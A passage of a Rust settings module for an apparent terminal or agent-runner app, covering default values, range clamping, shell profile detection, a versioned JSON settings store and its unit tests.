    pub sidebar_width: u16,
    /// The order the sidebar's sections were dragged into, as section ids.
    /// Empty = the built-in order. The webview drops ids it does not know
    /// and puts sections missing from the list at their built-in place.
    /// FRONTEND-ONLY consumer.
    #[serde(deserialize_with = "deserialize_section_order")]
    pub sidebar_section_order: Vec<String>,
}

/// Longest config path kept; a longer one is dropped rather than cut short
/// into another path.
pub const SECRET_SCAN_CONFIG_MAX_CHARS: usize = 4096;

impl Default for Settings {
    fn default() -> Self {
        Self {
            copy_on_select: default_copy_on_select(),
            scroll_wheel_speed: default_scroll_wheel_speed(),
            font_size: default_font_size(),
            font_family: default_font_family(),
            line_height: default_line_height(),
            text_contrast: TextContrast::default(),
            minimum_contrast: default_minimum_contrast(),
            synthetic_prompt_marks: default_synthetic_prompt_marks(),
            // Empty here on purpose: the PLATFORM defaults are filled by
            // `SettingsStore::new` on FIRST LOAD only (missing file / missing
            // key). An explicit `"shellProfiles": []` is a user's delete-all
            // and must never resurrect the defaults.
            shell_profiles: Vec::new(),
            default_exec_profile: default_exec_profile(),
            agent_ready_quiet_ms: default_agent_ready_quiet_ms(),
            agent_ready_max_wait_ms: default_agent_ready_max_wait_ms(),
            agent_stale_after_s: default_agent_stale_after_s(),
            idle_threshold_ms: default_idle_threshold_ms(),
            timer_confirm_ms: default_timer_confirm_ms(),
            timer_delivery_timeout_ms: default_timer_delivery_timeout_ms(),
            timer_dedupe_ms: default_timer_dedupe_ms(),
            timer_retention_hours: default_timer_retention_hours(),
            // Both TRUE on purpose — see the default fns for why an
            // existing settings.json must gain the behavior, not keep the
            // legacy passthrough.
            ctrl_v_pastes: default_ctrl_v_pastes(),
            ctrl_c_copy_only: default_ctrl_c_copy_only(),
            option_as_meta: false,
            close_successful_job_panes: true,
            agent_reap_orphans: default_agent_reap_orphans(),
            clipboard_writes: ClipboardWrites::default(),
            at_launch: AtLaunch::default(),
            editor_command: String::new(),
            secret_scan_before_agents: None,
            secret_scan_policy: SecretScanPolicy::default(),
            secret_scan_program: String::new(),
            secret_scan_config: String::new(),
            workspace_file: String::new(),
            work_item_folder: String::new(),
            command_stop_grace_s: default_command_stop_grace_s(),
            job_stop_grace_s: default_job_stop_grace_s(),
            restart_stop_grace_s: default_restart_stop_grace_s(),
            theme: Theme::default(),
            density: Density::default(),
            theme_name: String::new(),
            active_rows: default_active_rows(),
            command_activity_notice: ActivityNotice::Prompts,
            sidebar_shows: SidebarShows::default(),
            sidebar_order: SidebarOrder::default(),
            sidebar_hide_idle_projects: true,
            nav_bar_position: NavBarPosition::default(),
            sidebar_side: SidebarSide::default(),
            sidebar_width: DEFAULT_SIDEBAR_WIDTH,
            sidebar_section_order: Vec::new(),
        }
    }
}

fn default_agent_reap_orphans() -> bool {
    true
}

impl Settings {
    /// Clamp everything into its documented range. Called after every parse and
    /// before every write, so no out-of-range value ever reaches an actor or
    /// the disk.
    pub fn normalize(&mut self) {
        self.scroll_wheel_speed = self
            .scroll_wheel_speed
            .clamp(SCROLL_WHEEL_SPEED_RANGE.0, SCROLL_WHEEL_SPEED_RANGE.1);
        self.font_size = self.font_size.clamp(FONT_SIZE_RANGE.0, FONT_SIZE_RANGE.1);
        // NaN/inf cannot be clamped meaningfully (and JSON cannot even carry
        // them) — fall back to the default rather than propagate a poison
        // value into `cellH = font_size × line_height`.
        self.line_height = if self.line_height.is_finite() {
            self.line_height
                .clamp(LINE_HEIGHT_RANGE.0, LINE_HEIGHT_RANGE.1)
        } else {
            default_line_height()
        };
        self.minimum_contrast = if self.minimum_contrast.is_finite() {
            self.minimum_contrast
                .clamp(MINIMUM_CONTRAST_RANGE.0, MINIMUM_CONTRAST_RANGE.1)
        } else {
            default_minimum_contrast()
        };
        // "unknown font_family (anything other than the two bundled faces)
        // back to default" — the frontend builds the fallback stack, but the
        // HEAD of that stack must be a face we actually ship.
        if !FONT_FAMILIES.contains(&self.font_family.as_str()) {
            self.font_family = default_font_family();
        }
        // Prune entries the lenient `ShellProfile` parse let through with an
        // empty name or command — they can neither be listed nor spawned.
        // Deliberately NO refill here: an empty list can be a user's
        // delete-all (first-load refill lives in `SettingsStore::new`).
        self.shell_profiles
            .retain(|p| !p.name.trim().is_empty() && !p.command.trim().is_empty());
        self.agent_ready_quiet_ms = self
            .agent_ready_quiet_ms
            .clamp(AGENT_READY_QUIET_MS_RANGE.0, AGENT_READY_QUIET_MS_RANGE.1);
        self.agent_ready_max_wait_ms = self.agent_ready_max_wait_ms.clamp(
            AGENT_READY_MAX_WAIT_MS_RANGE.0,
            AGENT_READY_MAX_WAIT_MS_RANGE.1,
        );
        self.agent_stale_after_s = self
            .agent_stale_after_s
            .clamp(AGENT_STALE_AFTER_S_RANGE.0, AGENT_STALE_AFTER_S_RANGE.1);
        self.idle_threshold_ms = self
            .idle_threshold_ms
            .clamp(IDLE_THRESHOLD_MS_RANGE.0, IDLE_THRESHOLD_MS_RANGE.1);
        self.timer_confirm_ms = self
            .timer_confirm_ms
            .clamp(TIMER_CONFIRM_MS_RANGE.0, TIMER_CONFIRM_MS_RANGE.1);
        self.timer_delivery_timeout_ms = self.timer_delivery_timeout_ms.clamp(
            TIMER_DELIVERY_TIMEOUT_MS_RANGE.0,
            TIMER_DELIVERY_TIMEOUT_MS_RANGE.1,
        );
        self.timer_dedupe_ms = self
            .timer_dedupe_ms
            .clamp(TIMER_DEDUPE_MS_RANGE.0, TIMER_DEDUPE_MS_RANGE.1);
        self.timer_retention_hours = self
            .timer_retention_hours
            .clamp(TIMER_RETENTION_HOURS_RANGE.0, TIMER_RETENTION_HOURS_RANGE.1);
        self.active_rows = self
            .active_rows
            .clamp(ACTIVE_ROWS_RANGE.0, ACTIVE_ROWS_RANGE.1);
        self.sidebar_width = self
            .sidebar_width
            .clamp(SIDEBAR_WIDTH_RANGE.0, SIDEBAR_WIDTH_RANGE.1);
        // Section ids are short words; a duplicate or an oversized entry is
        // a hand edit and is dropped rather than carried along.
        let mut seen = std::collections::HashSet::new();
        self.sidebar_section_order.retain(|id| {
            !id.is_empty()
                && id.chars().count() <= SIDEBAR_SECTION_ID_MAX_CHARS
                && seen.insert(id.clone())
        });
        self.sidebar_section_order
            .truncate(SIDEBAR_SECTION_ORDER_MAX);
        for grace in [
            &mut self.command_stop_grace_s,
            &mut self.job_stop_grace_s,
            &mut self.restart_stop_grace_s,
        ] {
            *grace = (*grace).clamp(STOP_GRACE_S_RANGE.0, STOP_GRACE_S_RANGE.1);
        }
        let trimmed = self.editor_command.trim();
        if trimmed.len() != self.editor_command.len() {
            self.editor_command = trimmed.to_owned();
        }
        let trimmed = self.secret_scan_program.trim();
        if trimmed.len() != self.secret_scan_program.len() {
            self.secret_scan_program = trimmed.to_owned();
        }
        let trimmed = self.secret_scan_config.trim();
        if trimmed.len() != self.secret_scan_config.len() {
            self.secret_scan_config = trimmed.to_owned();
        }
        if self.secret_scan_config.chars().count() > SECRET_SCAN_CONFIG_MAX_CHARS {
            self.secret_scan_config.clear();
        }
        let trimmed = self.workspace_file.trim();
        if trimmed.len() != self.workspace_file.len() {
            self.workspace_file = trimmed.to_owned();
        }
        if self.workspace_file.chars().count() > SECRET_SCAN_CONFIG_MAX_CHARS {
            self.workspace_file.clear();
        }
        let trimmed = self.work_item_folder.trim();
        if trimmed.len() != self.work_item_folder.len() {
            self.work_item_folder = trimmed.to_owned();
        }
        if self.work_item_folder.chars().count() > SECRET_SCAN_CONFIG_MAX_CHARS {
            self.work_item_folder.clear();
        }
        if !is_theme_name(&self.theme_name) {
            self.theme_name.clear();
        }
    }

    /// The profile named `name`, only when it is ENABLED (the spawn paths
    /// must never resolve a profile the user switched off).
    pub fn enabled_profile(&self, name: &str) -> Option<&ShellProfile> {
        self.shell_profiles
            .iter()
            .find(|p| p.enabled && p.name == name)
    }

    /// The profile named `name` regardless of its enable toggle (settings UI).
    pub fn profile(&self, name: &str) -> Option<&ShellProfile> {
        self.shell_profiles.iter().find(|p| p.name == name)
    }
}

/// Split a profile's command LINE into program + args. Three regimes, in
/// order:
///
/// 1. The whole (trimmed) line names an existing FILE → it is the program,
///    no args. This is what makes the shipped Git Bash default
///    (`C:\Program Files\Git\bin\bash.exe` — spaces, no quotes) spawnable;
///    a whitespace split would have produced program `C:\Program`.
/// 2. The line starts with a double quote → the quoted token is the program,
///    the remainder splits on whitespace.
/// 3. Otherwise: naive whitespace split. Still no escape handling and no
///    quoting inside ARGUMENTS — the documented limitation.
pub fn split_command_line(line: &str) -> (String, Vec<String>) {
    let trimmed = line.trim();
    if !trimmed.is_empty() && Path::new(trimmed).is_file() {
        return (trimmed.to_owned(), Vec::new());
    }
    if let Some(rest) = trimmed.strip_prefix('"') {
        if let Some(end) = rest.find('"') {
            let program = rest[..end].to_owned();
            let args = rest[end + 1..]
                .split_whitespace()
                .map(|s| s.to_owned())
                .collect();
            return (program, args);
        }
    }
    let mut parts = trimmed.split_whitespace().map(|s| s.to_owned());
    let program = parts.next().unwrap_or_default();
    (program, parts.collect())
}

/// Standard Git-for-Windows install locations, probed in order.
const GIT_BASH_PATHS: [&str; 2] = [
    r"C:\Program Files\Git\bin\bash.exe",
    r"C:\Program Files (x86)\Git\bin\bash.exe",
];

/// First-load shell profiles. Windows ships exactly these three:
/// `Windows PowerShell` = `powershell.exe -NoLogo`, `Command Prompt` =
/// `C:\WINDOWS\system32\cmd.exe`, `Git Bash` resolved via the standard
/// install path and "marked disabled if missing". Unix gets a single `$SHELL`
/// entry.
pub fn platform_shell_profiles() -> Vec<ShellProfile> {
    if cfg!(windows) {
        let found = GIT_BASH_PATHS.iter().find(|p| Path::new(p).is_file());
        vec![
            ShellProfile {
                name: "Windows PowerShell".to_owned(),
                command: "powershell.exe -NoLogo".to_owned(),
                enabled: true,
            },
            ShellProfile {
                name: "Command Prompt".to_owned(),
                command: r"C:\WINDOWS\system32\cmd.exe".to_owned(),
                enabled: true,
            },
            ShellProfile {
                name: "Git Bash".to_owned(),
                // Missing → the canonical path is still recorded (so the
                // settings pane shows something editable), enabled = false.
                command: found.unwrap_or(&GIT_BASH_PATHS[0]).to_string(),
                enabled: found.is_some(),
            },
        ]
    } else {
        let shell = std::env::var("SHELL").unwrap_or_else(|_| "/bin/sh".to_owned());
        let name = Path::new(&shell)
            .file_name()
            .map(|s| s.to_string_lossy().into_owned())
            .unwrap_or_else(|| "shell".to_owned());
        vec![ShellProfile {
            name,
            command: shell,
            enabled: true,
        }]
    }
}

/// JSON store over an injected path. Loads on construction and persists
/// (atomically) on every mutation — same shape as [`crate::projects::ProjectStore`].
#[derive(Debug, Clone)]
pub struct SettingsStore {
    path: PathBuf,
    settings: Settings,
    /// Why the file must not be rewritten: it was written in a newer format
    /// than this build's. Every change is then refused.
    load_error: Option<String>,
}

/// The settings file's format, written into it as `formatVersion`. A file
/// with a higher one came from a newer build: this one reads what it can
/// but never rewrites it (see [`SettingsStore::new`]).
pub const SETTINGS_FORMAT: u64 = 1;

/// The key the format is kept under.
pub const FORMAT_KEY: &str = "formatVersion";

impl SettingsStore {
    /// `path` is the settings.json location (injected for tests). A missing,
    /// unreadable or unparseable file yields DEFAULTS, not an error — a
    /// corrupt settings file must never keep the app from starting.
    pub fn new(path: PathBuf) -> Self {
        let parsed = fs::read_to_string(&path)
            .ok()
            .and_then(|text| serde_json::from_str::<serde_json::Value>(&text).ok());
        // `"shellProfiles": []` is a user's delete-all and must stick across
        // a restart; a MISSING key (or an unreadable/unparseable file) is
        // first-load. Only first-load gets the platform defaults.
        let first_load = parsed
            .as_ref()
            .map(|v| v.get("shellProfiles").is_none())
            .unwrap_or(true);
        let format = parsed
            .as_ref()
            .and_then(|v| v.get(FORMAT_KEY))
            .map(|v| v.as_u64().unwrap_or(u64::MAX));
        let mut settings = parsed
            .and_then(|v| serde_json::from_value::<Settings>(v).ok())
            .unwrap_or_default();
        settings.normalize();
        if first_load && settings.shell_profiles.is_empty() {
            settings.shell_profiles = platform_shell_profiles();
        }
        let load_error = format.filter(|v| *v > SETTINGS_FORMAT).map(|v| {
            format!(
                "{} was written by a newer version of the app (settings format {v}; this version reads up to {SETTINGS_FORMAT}). It is left as it is, and settings cannot be changed in this version.",
                path.display()
            )
        });
        Self {
            path,
            settings,
            load_error,
        }
    }

    /// Why settings cannot be changed, while they cannot.
    pub fn load_error(&self) -> Option<&str> {
        self.load_error.as_deref()
    }

    /// Reload from disk (discards in-memory changes).
    pub fn reload(&mut self) {
        *self = Self::new(self.path.clone());
    }

    pub fn path(&self) -> &Path {
        &self.path
    }

    pub fn get(&self) -> &Settings {
        &self.settings
    }

    /// Replace the whole struct (the frontend has no Save button: every
    /// change is a full-struct `set_settings`). Returns the CLAMPED result —
    /// the caller echoes exactly what was persisted, so an out-of-range value
    /// snaps back visibly in the UI.
    pub fn set(&mut self, mut settings: Settings) -> Result<Settings, String> {
        if let Some(why) = &self.load_error {
            return Err(format!("nothing was saved: {why}"));
        }
        settings.normalize();
        // Identical after clamping → no disk touch. The pane fires a
        // full-struct set per control interaction; a value that didn't
        // actually change must not rewrite the file or ripple further.
        if settings != self.settings {
            self.settings = settings;
            self.save()?;
        }
        Ok(self.settings.clone())
    }

    fn save(&self) -> Result<(), String> {
        let mut value = serde_json::to_value(&self.settings).map_err(|e| e.to_string())?;
        if let Some(map) = value.as_object_mut() {
            map.insert(FORMAT_KEY.to_owned(), SETTINGS_FORMAT.into());
        }
        crate::atomic::write_json_atomic(&self.path, &value)
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Load-bearing: default OFF, permanently, and never enabled implicitly.
    /// A future change that flips this default must fail this test by name,
    /// not slip through.
    #[test]
    fn synthetic_prompt_marks_defaults_off_permanently() {
        assert!(
            !Settings::default().synthetic_prompt_marks,
            "synthetic_prompt_marks is opt-in — default OFF, permanently"
        );
        // …and a file that never mentions the field must not turn it on.
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(&path, r#"{"fontSize": 16}"#).unwrap();
        assert!(!SettingsStore::new(path).get().synthetic_prompt_marks);
    }

    #[test]
    fn a_saved_settings_file_carries_its_format() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let mut store = SettingsStore::new(path.clone());
        let mut next = store.get().clone();
        next.copy_on_select = !next.copy_on_select;
        store.set(next).unwrap();
        let saved: serde_json::Value =
            serde_json::from_str(&std::fs::read_to_string(&path).unwrap()).unwrap();
        assert_eq!(saved[FORMAT_KEY], SETTINGS_FORMAT);
        // And reads back as an ordinary settings file.
        let again = SettingsStore::new(path);
        assert_eq!(again.load_error(), None);
        assert_eq!(again.get(), store.get());
    }

    #[test]
    fn an_older_build_refuses_to_rewrite_a_newer_settings_format() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        let text = r#"{"formatVersion": 99, "fontSize": 20, "somethingNew": true}"#;
        std::fs::write(&path, text).unwrap();
        let mut store = SettingsStore::new(path.clone());
        let why = store.load_error().expect("refused").to_owned();
        assert!(why.contains("newer version"), "{why}");
        let mut next = store.get().clone();
        next.font_size = 12;
        let err = store.set(next).unwrap_err();
        assert!(err.contains("nothing was saved"), "{err}");
        assert_eq!(std::fs::read_to_string(&path).unwrap(), text);
    }

    #[test]
    fn missing_file_is_defaults_not_an_error() {
        let dir = tempfile::tempdir().unwrap();
        let store = SettingsStore::new(dir.path().join("nested").join("settings.json"));
        let s = store.get();
        assert!(!s.copy_on_select);
        assert_eq!(s.scroll_wheel_speed, 3);
        assert_eq!(s.font_size, 14);
        assert_eq!(s.font_family, "Geist Mono");
        assert_eq!(s.line_height, 1.2);
        assert!(!s.synthetic_prompt_marks);
        // The clipboard keys are the one settings whose missing
        // fields must default ON (deliberate upgrade behavior).
        assert!(s.ctrl_v_pastes);
        assert!(s.ctrl_c_copy_only);
        assert!(!s.shell_profiles.is_empty(), "platform defaults fill in");
        assert_eq!(
            s.default_exec_profile,
            if cfg!(windows) { "cmd" } else { "sh" }
        );
    }

    #[test]
    fn corrupt_file_is_defaults_not_an_error() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        // Corrupt counts as first-load: defaults INCLUDING platform profiles.
        let expected = {
            let mut d = Settings::default();
            d.normalize();
            d.shell_profiles = platform_shell_profiles();
            d
        };
        for garbage in ["{not json", "", "[]", r#"{"fontSize": "big"}"#] {
            fs::write(&path, garbage).unwrap();
            let store = SettingsStore::new(path.clone());
            assert_eq!(
                store.get(),
                &expected,
                "garbage {garbage:?} must degrade to defaults"
            );
        }
    }

    #[test]
    fn partial_file_fills_per_field() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        // Only two fields present (+ one unknown key, which is ignored).
        fs::write(
            &path,
            r#"{"copyOnSelect": true, "fontFamily": "JetBrains Mono", "letterSpacing": 3}"#,
        )
        .unwrap();
        let store = SettingsStore::new(path);
        let s = store.get();
        assert!(s.copy_on_select, "present field wins");
        assert_eq!(s.font_family, "JetBrains Mono");
        // …everything else falls back per field, not to a whole-struct reset.
        assert_eq!(s.scroll_wheel_speed, 3);
        assert_eq!(s.font_size, 14);
        assert_eq!(s.line_height, 1.2);
    }

    #[test]
    fn out_of_range_values_clamp_to_the_nearest_bound() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        // Both sides of every numeric bound, plus an unknown font family.
        for (json, want_speed, want_size, want_lh, want_family) in [
            (
                r#"{"scrollWheelSpeed":0,"fontSize":1,"lineHeight":0.1,"fontFamily":"Comic Sans"}"#,
                1u8,
                10u8,
                1.0f32,
                "Geist Mono",
            ),
            (
                r#"{"scrollWheelSpeed":99,"fontSize":200,"lineHeight":9.0,"fontFamily":"MonoLisa"}"#,
                6,
                18,
                1.8,
                "Geist Mono",
            ),
            // In-range values survive untouched (both bounds are inclusive).
            (
                r#"{"scrollWheelSpeed":1,"fontSize":10,"lineHeight":1.0,"fontFamily":"JetBrains Mono"}"#,
                1,
                10,
                1.0,
                "JetBrains Mono",
            ),
            (
                r#"{"scrollWheelSpeed":6,"fontSize":18,"lineHeight":1.8,"fontFamily":"Geist Mono"}"#,
                6,
                18,
                1.8,
                "Geist Mono",
            ),
        ] {
            fs::write(&path, json).unwrap();
            let store = SettingsStore::new(path.clone());
            let s = store.get();
            assert_eq!(s.scroll_wheel_speed, want_speed, "{json}");
            assert_eq!(s.font_size, want_size, "{json}");
            assert_eq!(s.line_height, want_lh, "{json}");
            assert_eq!(s.font_family, want_family, "{json}");
        }
    }

    /// Text contrast defaults to medium and loads a bad word as that
    /// default; minimum contrast defaults to 4.5, clamps into 1..=21 and
    /// loads anything but a number as the default. Saved strong / off load
    /// as saved, and a file without either key gets the defaults. The UI
    /// pins the same defaults on its side.
    #[test]
    fn text_contrast_settings_default_parse_and_clamp() {
        let d = Settings::default();
        assert_eq!(d.text_contrast, TextContrast::Medium);
        assert_eq!(d.minimum_contrast, 4.5);
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        for (json, want_tc, want_mc) in [
            (
                r#"{"textContrast":"light","minimumContrast":4.5}"#,
                TextContrast::Light,
                4.5f32,
            ),
            (
                r#"{"textContrast":"none","minimumContrast":3}"#,
                TextContrast::None,
                3.0,
            ),
            (
                r#"{"textContrast":"medium","minimumContrast":0.2}"#,
                TextContrast::Medium,
                1.0,
            ),
            (
                r#"{"textContrast":"bold","minimumContrast":99}"#,
                TextContrast::Medium,
                21.0,
            ),
            (
                r#"{"textContrast":7,"minimumContrast":"high"}"#,
                TextContrast::Medium,
                4.5,
            ),
            (
                r#"{"textContrast":"strong","minimumContrast":1}"#,
                TextContrast::Strong,
                1.0,
            ),
            (r#"{}"#, TextContrast::Medium, 4.5),
        ] {
            fs::write(&path, json).unwrap();
            let s = SettingsStore::new(path.clone()).get().clone();
            assert_eq!(s.text_contrast, want_tc, "{json}");
            assert_eq!(s.minimum_contrast, want_mc, "{json}");
        }
        let wire = serde_json::to_value(Settings::default()).unwrap();
        assert_eq!(wire["textContrast"], "medium");
        assert_eq!(wire["minimumContrast"], 4.5);
    }

    /// The agent knobs clamp like every other numeric field and default to
    /// a 750 ms quiet window and a 900 s stale threshold.
    #[test]
    fn agent_settings_default_and_clamp() {
        let d = Settings::default();
        assert_eq!(d.agent_ready_quiet_ms, 750);
        assert_eq!(d.agent_ready_max_wait_ms, 5000);
        assert_eq!(d.agent_stale_after_s, 900);
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(
            &path,
            r#"{"agentReadyQuietMs": 10, "agentReadyMaxWaitMs": 5, "agentStaleAfterS": 1}"#,
        )
        .unwrap();
        let s = SettingsStore::new(path.clone());
        assert_eq!(s.get().agent_ready_quiet_ms, 250);
        assert_eq!(s.get().agent_ready_max_wait_ms, 1000);
        assert_eq!(s.get().agent_stale_after_s, 30);
        fs::write(&path, r#"{"agentReadyQuietMs": 99999, "agentReadyMaxWaitMs": 99999, "agentStaleAfterS": 999999}"#).unwrap();
        let s = SettingsStore::new(path);
        assert_eq!(s.get().agent_ready_quiet_ms, 5000);
        assert_eq!(s.get().agent_ready_max_wait_ms, 20_000);
        assert_eq!(s.get().agent_stale_after_s, 86_400);
    }

    /// The stop grace periods have their documented defaults (a command 3
    /// s, a job's pane 10 s, a restart 1 s), take 0, and clamp to 60.
    #[test]
    fn stop_grace_settings_default_and_clamp() {
        let d = Settings::default();
        assert_eq!(
            (
                d.command_stop_grace_s,
                d.job_stop_grace_s,
                d.restart_stop_grace_s
            ),
            (3, 10, 1)
        );
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(
            &path,
            r#"{"commandStopGraceS": 0, "jobStopGraceS": 600, "restartStopGraceS": 7}"#,
        )
        .unwrap();
        let s = SettingsStore::new(path);
        assert_eq!(s.get().command_stop_grace_s, 0);
        assert_eq!(s.get().job_stop_grace_s, 60);
        assert_eq!(s.get().restart_stop_grace_s, 7);
    }

    /// The timer knobs have documented defaults and clamp like every other
    /// numeric field.
    #[test]
    fn timer_settings_default_and_clamp() {
        let d = Settings::default();
        assert_eq!(d.idle_threshold_ms, 120_000);
        assert_eq!(d.timer_confirm_ms, 5_000);
        assert_eq!(d.timer_delivery_timeout_ms, 30_000);
        assert_eq!(d.timer_dedupe_ms, 5_000);
        assert_eq!(d.timer_retention_hours, 24);
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(
            &path,
            r#"{"idleThresholdMs": 1, "timerDeliveryTimeoutMs": 1, "timerRetentionHours": 0}"#,
        )
        .unwrap();
        let s = SettingsStore::new(path.clone());
        assert_eq!(s.get().idle_threshold_ms, 1_000);
        assert_eq!(s.get().timer_delivery_timeout_ms, 1_000);
        assert_eq!(s.get().timer_retention_hours, 1);
        // 0 is IN range for the two "disable me" knobs and survives untouched.
        assert_eq!(
            s.get().timer_confirm_ms,
            5_000,
            "untouched key keeps its default"
        );
        fs::write(
            &path,
            r#"{"idleThresholdMs": 99999999, "timerConfirmMs": 0, "timerDedupeMs": 0, "timerRetentionHours": 99999}"#,
        )
        .unwrap();
        let s = SettingsStore::new(path);
        assert_eq!(s.get().idle_threshold_ms, 3_600_000);
        assert_eq!(s.get().timer_confirm_ms, 0);
        assert_eq!(s.get().timer_dedupe_ms, 0);
        assert_eq!(s.get().timer_retention_hours, 720);
    }

    /// The clipboard keys default ON, and the TRUE serde default is
    /// DELIBERATE — a pre-settings.json that never mentions either
    /// field must gain the new behavior on upgrade (the requirement was: a
    /// reflexive ^V should paste, a reflexive ^C must not kill a long agent
    /// run), not keep the legacy passthrough.
    #[test]
    fn clipboard_keys_default_on_and_existing_files_gain_the_behavior() {
        let d = Settings::default();
        assert!(d.ctrl_v_pastes, "ctrl_v_pastes defaults ON");
        assert!(d.ctrl_c_copy_only, "ctrl_c_copy_only defaults ON");
        // A file written before (neither field present): both land
        // ON, and the present fields still win.
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(&path, r#"{"copyOnSelect": true, "fontSize": 16}"#).unwrap();
        let store = SettingsStore::new(path);
        let s = store.get();
        assert!(
            s.ctrl_v_pastes,
            "missing field falls to the TRUE default, not FALSE"
        );
        assert!(
            s.ctrl_c_copy_only,
            "missing field falls to the TRUE default, not FALSE"
        );
        assert!(s.copy_on_select, "a present field still wins");
        assert_eq!(s.font_size, 16);
    }

    /// An explicit `false` is honored (the pane's OFF toggle) and
    /// round-trips across a full-struct `set` and a restart — the bools need
    /// no clamping, so the round-trip is the whole "clamp/round-trip like
    /// copy_on_select" surface for these fields.
    #[test]
    fn clipboard_keys_explicit_false_round_trips() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(
            &path,
            r#"{"copyOnSelect": true, "ctrlVPastes": false, "ctrlCCopyOnly": false}"#,
        )
        .unwrap();
        let mut store = SettingsStore::new(path.clone());
        let s = store.get();
        assert!(!s.ctrl_v_pastes, "explicit false is honored");
        assert!(!s.ctrl_c_copy_only, "explicit false is honored");
        // The pane fires a full-struct set per control interaction; the
        // false values must survive that write and a fresh load.
        store.set(store.get().clone()).unwrap();
        let reopened = SettingsStore::new(path);
        assert!(
            !reopened.get().ctrl_v_pastes,
            "false survives set + restart"
        );
        assert!(
            !reopened.get().ctrl_c_copy_only,
            "false survives set + restart"
        );
        assert!(reopened.get().copy_on_select, "unrelated fields untouched");
    }

    /// The ACTIVE list's height defaults to five rows and is clamped; the
    /// command notice defaults to prompts, and a word it does not know
    /// loads as that default without resetting anything else.
    #[test]
    fn active_rows_and_the_command_notice_default_clamp_and_round_trip() {
        let d = Settings::default();
        assert_eq!(d.active_rows, 5);
        assert_eq!(d.command_activity_notice, ActivityNotice::Prompts);
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        std::fs::write(
            &path,
            r#"{"activeRows": 99, "commandActivityNotice": "output", "fontSize": 15}"#,
        )
        .unwrap();
        let store = SettingsStore::new(path.clone());
        let s = store.get();
        assert_eq!(s.active_rows, ACTIVE_ROWS_RANGE.1);
        assert_eq!(s.command_activity_notice, ActivityNotice::Output);
        std::fs::write(
            &path,
            r#"{"activeRows": 0, "commandActivityNotice": "loud", "fontSize": 15}"#,
        )
        .unwrap();
        let store = SettingsStore::new(path);
        let s = store.get();
        assert_eq!(s.active_rows, ACTIVE_ROWS_RANGE.0);
        assert_eq!(s.command_activity_notice, ActivityNotice::Prompts);
        assert_eq!(s.font_size, 15, "the rest of the file still loads");
        let json = serde_json::to_value(Settings::default()).unwrap();
        assert_eq!(json["commandActivityNotice"], "prompts");
        assert_eq!(json["activeRows"], 5);
    }

    /// Both sidebar parts with projects on top by default; each known word
    /// round-trips, and an unknown one loads as the default without
    /// resetting anything else.
    #[test]
    fn sidebar_parts_and_order_default_parse_and_round_trip() {
        let d = Settings::default();
        assert_eq!(d.sidebar_shows, SidebarShows::Both);
        assert_eq!(d.sidebar_order, SidebarOrder::ProjectsFirst);
        let json = serde_json::to_value(&d).unwrap();
        assert_eq!(json["sidebarShows"], "both");
        assert_eq!(json["sidebarOrder"], "projects-first");
        for (word, want) in [
            ("both", SidebarShows::Both),
            ("projects", SidebarShows::Projects),
            ("workspace", SidebarShows::Workspace),
        ] {
            let s: Settings =
                serde_json::from_value(serde_json::json!({ "sidebarShows": word })).unwrap();
            assert_eq!(s.sidebar_shows, want);
            assert_eq!(serde_json::to_value(&s).unwrap()["sidebarShows"], word);
        }
        for (word, want) in [
            ("projects-first", SidebarOrder::ProjectsFirst),
            ("workspace-first", SidebarOrder::WorkspaceFirst),
        ] {
            let s: Settings =
                serde_json::from_value(serde_json::json!({ "sidebarOrder": word })).unwrap();
            assert_eq!(s.sidebar_order, want);
            assert_eq!(serde_json::to_value(&s).unwrap()["sidebarOrder"], word);
        }
        let s: Settings = serde_json::from_value(serde_json::json!({
            "fontSize": 16,
            "sidebarShows": "neither",
            "sidebarOrder": 3,
        }))
        .unwrap();
        assert_eq!(s.sidebar_shows, SidebarShows::Both);
        assert_eq!(s.sidebar_order, SidebarOrder::ProjectsFirst);
        assert_eq!(
            s.font_size, 16,
            "a bad sidebar value must not reset other fields"
        );
    }

    /// The window layout: icon bar on the left, sidebar on the left at its
    /// built-in width and order by default; each known word round-trips, a
    /// width is clamped, and a bad value of any of them loads as its default
    /// without resetting anything else.
    #[test]
    fn window_layout_defaults_parse_clamp_and_round_trip() {
        let d = Settings::default();
        assert_eq!(d.nav_bar_position, NavBarPosition::Left);
        assert_eq!(d.sidebar_side, SidebarSide::Left);
        assert_eq!(d.sidebar_width, DEFAULT_SIDEBAR_WIDTH);
        assert!(d.sidebar_section_order.is_empty());
        let json = serde_json::to_value(&d).unwrap();
        assert_eq!(json["navBarPosition"], "left");
        assert_eq!(json["sidebarSide"], "left");
        assert_eq!(json["sidebarWidth"], 260);
        assert_eq!(json["sidebarSectionOrder"], serde_json::json!([]));
        for (word, want) in [
            ("left", NavBarPosition::Left),
            ("right", NavBarPosition::Right),
            ("top", NavBarPosition::Top),
            ("bottom", NavBarPosition::Bottom),
        ] {
            let s: Settings =
                serde_json::from_value(serde_json::json!({ "navBarPosition": word })).unwrap();
            assert_eq!(s.nav_bar_position, want);
            assert_eq!(serde_json::to_value(&s).unwrap()["navBarPosition"], word);
        }
        for (word, want) in [("left", SidebarSide::Left), ("right", SidebarSide::Right)] {
            let s: Settings =
                serde_json::from_value(serde_json::json!({ "sidebarSide": word })).unwrap();
            assert_eq!(s.sidebar_side, want);
            assert_eq!(serde_json::to_value(&s).unwrap()["sidebarSide"], word);
        }

        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("settings.json");
        fs::write(
            &path,
            r#"{"navBarPosition": "top", "sidebarSide": "right", "sidebarWidth": 333,
